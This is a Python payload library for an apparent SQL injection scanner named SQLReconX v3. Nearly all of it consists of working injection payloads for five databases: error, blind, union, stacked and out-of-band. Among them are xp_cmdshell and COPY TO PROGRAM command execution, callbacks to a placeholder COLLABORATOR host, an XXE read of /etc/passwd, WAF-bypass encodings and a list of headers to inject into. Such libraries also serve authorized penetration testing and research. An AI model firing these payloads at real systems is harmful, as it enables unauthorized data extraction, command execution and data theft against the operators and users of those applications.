"""
SQLReconX v3 — Payload Library
Covers: MySQL, PostgreSQL, MSSQL, Oracle, SQLite
Injection types: error, boolean, time, union, stacked, OOB,
                 second-order, header, JSON, XML
"""

BASE_PAYLOADS = {

    # ------------------------------------------------------------------ #
    #  ERROR-BASED
    # ------------------------------------------------------------------ #
    "error": [
        # Generic break characters
        {"id": "err_sq",            "payload": "'",                          "context": "string",  "database": "any"},
        {"id": "err_dq",            "payload": '"',                          "context": "string",  "database": "any"},
        {"id": "err_paren",         "payload": "')",                         "context": "string",  "database": "any"},
        {"id": "err_paren2",        "payload": "'))",                        "context": "string",  "database": "any"},
        {"id": "err_comment1",      "payload": "' --",                       "context": "string",  "database": "any"},
        {"id": "err_comment2",      "payload": "' #",                        "context": "string",  "database": "MySQL"},
        {"id": "err_comment3",      "payload": "' /*",                       "context": "string",  "database": "any"},
        # MySQL extractvalue / updatexml
        {"id": "err_mysql_extval",  "payload": "' AND extractvalue(1,concat(0x7e,database()))-- -", "context": "string", "database": "MySQL"},
        {"id": "err_mysql_upxml",   "payload": "' AND updatexml(1,concat(0x7e,version()),1)-- -",   "context": "string", "database": "MySQL"},
        {"id": "err_mysql_floor",   "payload": "' AND (SELECT 1 FROM(SELECT COUNT(*),concat(database(),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)-- -", "context": "string", "database": "MySQL"},
        # PostgreSQL cast error
        {"id": "err_pg_cast",       "payload": "' AND CAST((SELECT version()) AS INT)-- -",         "context": "string", "database": "PostgreSQL"},
        {"id": "err_pg_div",        "payload": "' AND 1=CAST((SELECT current_database()) AS INT)-- -", "context": "string", "database": "PostgreSQL"},
        # MSSQL
        {"id": "err_mssql_convert", "payload": "' AND 1=CONVERT(int,(SELECT TOP 1 DB_NAME()))-- -", "context": "string", "database": "MSSQL"},
        {"id": "err_mssql_unclosed","payload": "' ;--",                                             "context": "string", "database": "MSSQL"},
        # Oracle
        {"id": "err_oracle_rownum", "payload": "' AND ROWNUM=ROWNUM-- -",                          "context": "string", "database": "Oracle"},
        {"id": "err_oracle_utl",    "payload": "' AND 1=utl_inaddr.get_host_name((SELECT user FROM dual))-- -", "context": "string", "database": "Oracle"},
        # SQLite
        {"id": "err_sqlite_sq",     "payload": "' AND 1=1-- -",                                    "context": "string", "database": "SQLite"},
    ],

    # ------------------------------------------------------------------ #
    #  BOOLEAN-BASED BLIND
    # ------------------------------------------------------------------ #
    "boolean": [
        # Numeric context
        {"id": "bool_num_true",     "payload": "1 AND 1=1",                 "context": "true",  "database": "any"},
        {"id": "bool_num_false",    "payload": "1 AND 1=2",                 "context": "false", "database": "any"},
        {"id": "bool_num_true2",    "payload": "1 AND 2>1",                 "context": "true",  "database": "any"},
        {"id": "bool_num_false2",   "payload": "1 AND 2<1",                 "context": "false", "database": "any"},
        # String context
        {"id": "bool_str_true",     "payload": "1' AND '1'='1",             "context": "true",  "database": "any"},
        {"id": "bool_str_false",    "payload": "1' AND '1'='2",             "context": "false", "database": "any"},
        {"id": "bool_or_true",      "payload": "1' OR '1'='1",              "context": "true",  "database": "any"},
        {"id": "bool_or_false",     "payload": "1' OR '1'='2",              "context": "false", "database": "any"},
        # Comment terminators
        {"id": "bool_hash_true",    "payload": "1' AND 1=1#",               "context": "true",  "database": "MySQL"},
        {"id": "bool_hash_false",   "payload": "1' AND 1=2#",               "context": "false", "database": "MySQL"},
        {"id": "bool_dash_true",    "payload": "1' AND 1=1-- -",            "context": "true",  "database": "any"},
        {"id": "bool_dash_false",   "payload": "1' AND 1=2-- -",            "context": "false", "database": "any"},
        # Subtraction trick
        {"id": "bool_sub_true",     "payload": "1-0",                       "context": "true",  "database": "any"},
        {"id": "bool_sub_false",    "payload": "1-1",                       "context": "false", "database": "any"},
        # MySQL specific
        {"id": "bool_mysql_true",   "payload": "1' AND SUBSTRING(version(),1,1)='5",  "context": "true",  "database": "MySQL"},
        {"id": "bool_mysql_false",  "payload": "1' AND SUBSTRING(version(),1,1)='9",  "context": "false", "database": "MySQL"},
    ],

    # ------------------------------------------------------------------ #
    #  TIME-BASED BLIND
    # ------------------------------------------------------------------ #
    "time": [
        {"id": "time_mysql_sleep",      "payload": "1' AND SLEEP(5)-- -",                             "context": "time", "database": "MySQL"},
        {"id": "time_mysql_benchmark",  "payload": "1' AND BENCHMARK(5000000,MD5(1))-- -",            "context": "time", "database": "MySQL"},
        {"id": "time_pg_sleep",         "payload": "1'; SELECT pg_sleep(5)-- -",                      "context": "time", "database": "PostgreSQL"},
        {"id": "time_pg_sleep2",        "payload": "1' AND 1=(SELECT 1 FROM pg_sleep(5))-- -",        "context": "time", "database": "PostgreSQL"},
        {"id": "time_mssql_wait",       "payload": "1'; WAITFOR DELAY '0:0:5'-- -",                   "context": "time", "database": "MSSQL"},
        {"id": "time_mssql_wait2",      "payload": "1' IF (1=1) WAITFOR DELAY '0:0:5'-- -",          "context": "time", "database": "MSSQL"},
        {"id": "time_oracle_heavy",     "payload": "1' AND 1=1 AND ROWNUM<(SELECT COUNT(*) FROM all_objects)-- -", "context": "time", "database": "Oracle"},
        {"id": "time_sqlite_randomblob","payload": "1' AND 1=1 AND randomblob(500000000)-- -",        "context": "time", "database": "SQLite"},
        # Numeric context variants
        {"id": "time_mysql_num",        "payload": "1 AND SLEEP(5)",                                  "context": "time", "database": "MySQL"},
        {"id": "time_pg_num",           "payload": "1; SELECT pg_sleep(5)",                           "context": "time", "database": "PostgreSQL"},
    ],

    # ------------------------------------------------------------------ #
    #  UNION-BASED
    # ------------------------------------------------------------------ #
    "union": [
        {"id": "union_order_1",    "payload": "' ORDER BY 1-- -",           "context": "union_probe", "database": "any"},
        {"id": "union_order_2",    "payload": "' ORDER BY 2-- -",           "context": "union_probe", "database": "any"},
        {"id": "union_order_3",    "payload": "' ORDER BY 3-- -",           "context": "union_probe", "database": "any"},
        {"id": "union_order_4",    "payload": "' ORDER BY 4-- -",           "context": "union_probe", "database": "any"},
        {"id": "union_order_5",    "payload": "' ORDER BY 5-- -",           "context": "union_probe", "database": "any"},
        {"id": "union_null_1",     "payload": "' UNION SELECT NULL-- -",    "context": "union_null",  "database": "any"},
        {"id": "union_null_2",     "payload": "' UNION SELECT NULL,NULL-- -", "context": "union_null", "database": "any"},
        {"id": "union_null_3",     "payload": "' UNION SELECT NULL,NULL,NULL-- -", "context": "union_null", "database": "any"},
        {"id": "union_null_4",     "payload": "' UNION SELECT NULL,NULL,NULL,NULL-- -", "context": "union_null", "database": "any"},
        {"id": "union_null_5",     "payload": "' UNION SELECT NULL,NULL,NULL,NULL,NULL-- -", "context": "union_null", "database": "any"},
        # Version extraction probes
        {"id": "union_mysql_ver",  "payload": "' UNION SELECT version(),NULL-- -",  "context": "union_extract", "database": "MySQL"},
        {"id": "union_pg_ver",     "payload": "' UNION SELECT version(),NULL-- -",  "context": "union_extract", "database": "PostgreSQL"},
        {"id": "union_mssql_ver",  "payload": "' UNION SELECT @@version,NULL-- -",  "context": "union_extract", "database": "MSSQL"},
        # Comment variants
        {"id": "union_hash",       "payload": "' UNION SELECT NULL#",               "context": "union_null",  "database": "MySQL"},
        {"id": "union_pct",        "payload": "' UNION SELECT NULL%00",             "context": "union_null",  "database": "any"},
    ],

    # ------------------------------------------------------------------ #
    #  STACKED QUERIES
    # ------------------------------------------------------------------ #
    "stacked": [
        {"id": "stack_mysql_select",   "payload": "1'; SELECT 1-- -",                               "context": "stacked", "database": "MySQL"},
        {"id": "stack_pg_select",      "payload": "1'; SELECT 1-- -",                               "context": "stacked", "database": "PostgreSQL"},
        {"id": "stack_mssql_exec",     "payload": "1'; EXEC xp_cmdshell('echo pwned')-- -",         "context": "stacked", "database": "MSSQL"},
        {"id": "stack_mssql_sp",       "payload": "1'; EXEC sp_who-- -",                            "context": "stacked", "database": "MSSQL"},
        {"id": "stack_pg_copy",        "payload": "1'; COPY (SELECT 1) TO '/tmp/sqrx_test'-- -",   "context": "stacked", "database": "PostgreSQL"},
        {"id": "stack_mysql_drop_test","payload": "1'; SELECT SLEEP(0)-- -",                        "context": "stacked", "database": "MySQL"},
        {"id": "stack_semicolon",      "payload": "1; SELECT 1",                                    "context": "stacked", "database": "any"},
        {"id": "stack_paren_close",    "payload": "1); SELECT 1-- -",                               "context": "stacked", "database": "any"},
    ],

    # ------------------------------------------------------------------ #
    #  OUT-OF-BAND (OOB)
    # ------------------------------------------------------------------ #
    "oob": [
        {"id": "oob_mysql_load",       "payload": "' UNION SELECT LOAD_FILE('\\\\\\\\COLLABORATOR\\\\a')-- -",              "context": "oob", "database": "MySQL"},
        {"id": "oob_mysql_outfile",    "payload": "' UNION SELECT 1 INTO OUTFILE '\\\\\\\\COLLABORATOR\\\\x'-- -",          "context": "oob", "database": "MySQL"},
        {"id": "oob_pg_copy",          "payload": "'; COPY (SELECT '') TO PROGRAM 'nslookup COLLABORATOR'-- -",              "context": "oob", "database": "PostgreSQL"},
        {"id": "oob_mssql_dns",        "payload": "'; EXEC master..xp_dirtree '\\\\\\\\COLLABORATOR\\\\x'-- -",             "context": "oob", "database": "MSSQL"},
        {"id": "oob_mssql_openrowset", "payload": "'; EXEC master..xp_fileexist '\\\\\\\\COLLABORATOR\\\\x'-- -",          "context": "oob", "database": "MSSQL"},
        {"id": "oob_oracle_utl_http",  "payload": "' UNION SELECT UTL_HTTP.request('http://COLLABORATOR') FROM dual-- -",   "context": "oob", "database": "Oracle"},
        {"id": "oob_oracle_utl_file",  "payload": "' UNION SELECT UTL_INADDR.get_host_address('COLLABORATOR') FROM dual-- -", "context": "oob", "database": "Oracle"},
    ],

    # ------------------------------------------------------------------ #
    #  SECOND-ORDER INJECTION (stored payloads that fire on retrieval)
    # ------------------------------------------------------------------ #
    "second_order": [
        {"id": "so_sq",            "payload": "'",                           "context": "second_order", "database": "any"},
        {"id": "so_bs",            "payload": "\\'",                         "context": "second_order", "database": "any"},
        {"id": "so_null",          "payload": "\\x00",                       "context": "second_order", "database": "any"},
        {"id": "so_comment",       "payload": "'--",                         "context": "second_order", "database": "any"},
        {"id": "so_sleep",         "payload": "' AND SLEEP(5)-- -",          "context": "second_order", "database": "MySQL"},
        {"id": "so_pg_sleep",      "payload": "' AND (SELECT 1 FROM pg_sleep(5))='1",  "context": "second_order", "database": "PostgreSQL"},
        {"id": "so_update",        "payload": "', column_name='injected",    "context": "second_order", "database": "any"},
    ],

    # ------------------------------------------------------------------ #
    #  HEADER INJECTION
    #  These go into X-Forwarded-For, User-Agent, Referer, etc.
    # ------------------------------------------------------------------ #
    "header": [
        {"id": "hdr_sq",           "payload": "'",                           "context": "header", "database": "any"},
        {"id": "hdr_sleep",        "payload": "' AND SLEEP(5)-- -",          "context": "header", "database": "MySQL"},
        {"id": "hdr_pg_sleep",     "payload": "' AND (SELECT 1 FROM pg_sleep(5))-- -", "context": "header", "database": "PostgreSQL"},
        {"id": "hdr_mssql_wait",   "payload": "'; WAITFOR DELAY '0:0:5'-- -", "context": "header", "database": "MSSQL"},
        {"id": "hdr_bool_true",    "payload": "' AND '1'='1",               "context": "header", "database": "any"},
        {"id": "hdr_bool_false",   "payload": "' AND '1'='2",               "context": "header", "database": "any"},
        {"id": "hdr_union",        "payload": "' UNION SELECT NULL-- -",     "context": "header", "database": "any"},
        {"id": "hdr_extractvalue", "payload": "' AND extractvalue(1,concat(0x7e,database()))-- -", "context": "header", "database": "MySQL"},
        {"id": "hdr_xff_basic",    "payload": "127.0.0.1' OR '1'='1",       "context": "header", "database": "any"},
        {"id": "hdr_xff_sleep",    "payload": "127.0.0.1' AND SLEEP(5)-- -","context": "header", "database": "MySQL"},
    ],

    # ------------------------------------------------------------------ #
    #  JSON BODY INJECTION
    # ------------------------------------------------------------------ #
    "json": [
        {"id": "json_sq",          "payload": "'",                           "context": "json", "database": "any"},
        {"id": "json_bool_true",   "payload": "1 AND 1=1",                  "context": "json", "database": "any"},
        {"id": "json_bool_false",  "payload": "1 AND 1=2",                  "context": "json", "database": "any"},
        {"id": "json_sleep",       "payload": "1' AND SLEEP(5)-- -",         "context": "json", "database": "MySQL"},
        {"id": "json_pg_sleep",    "payload": "1'; SELECT pg_sleep(5)-- -", "context": "json", "database": "PostgreSQL"},
        {"id": "json_union",       "payload": "' UNION SELECT NULL-- -",     "context": "json", "database": "any"},
        {"id": "json_error",       "payload": "' AND extractvalue(1,concat(0x7e,version()))-- -", "context": "json", "database": "MySQL"},
        {"id": "json_sq_num",      "payload": "1; SELECT 1",                "context": "json", "database": "any"},
    ],

    # ------------------------------------------------------------------ #
    #  XML BODY INJECTION
    # ------------------------------------------------------------------ #
    "xml": [
        {"id": "xml_sq",           "payload": "'",                           "context": "xml", "database": "any"},
        {"id": "xml_bool_true",    "payload": "1 AND 1=1",                  "context": "xml", "database": "any"},
        {"id": "xml_bool_false",   "payload": "1 AND 1=2",                  "context": "xml", "database": "any"},
        {"id": "xml_sleep",        "payload": "1' AND SLEEP(5)-- -",         "context": "xml", "database": "MySQL"},
        {"id": "xml_union",        "payload": "' UNION SELECT NULL-- -",     "context": "xml", "database": "any"},
        {"id": "xml_entity",       "payload": "<!DOCTYPE x [<!ENTITY xxe SYSTEM 'file:///etc/passwd'>]>&xxe;", "context": "xml_entity", "database": "any"},
        {"id": "xml_sq2",          "payload": "&apos;",                      "context": "xml", "database": "any"},
    ],
}

# WAF bypass encoding variants
BYPASS_OPERATORS = {
    "space":   ["/**/", "+", "%09", "%0a", "%0d", "`", "%20"],
    "and":     ["&&", "AND", "%26%26", "/*!AND*/"],
    "or":      ["||", "OR", "%7C%7C", "/*!OR*/"],
    "true":    ["1", "2-1", "1=1", "'1'='1'", "0x31=0x31"],
    "false":   ["0", "1=2", "'1'='2'", "0x31=0x32"],
    "comment": ["-- -", "--", "#", "/*", "/*!"],
    "quote":   ["'", "%27", "\\'", "%2527"],
}

# Headers to test for header injection
INJECTABLE_HEADERS = [
    "X-Forwarded-For",
    "X-Forwarded-Host",
    "X-Real-IP",
    "User-Agent",
    "Referer",
    "X-Custom-Header",
    "X-Originating-IP",
    "Client-IP",
    "True-Client-IP",
    "X-Remote-IP",
    "X-Remote-Addr",
    "CF-Connecting-IP",
    "X-ProxyUser-Ip",
]
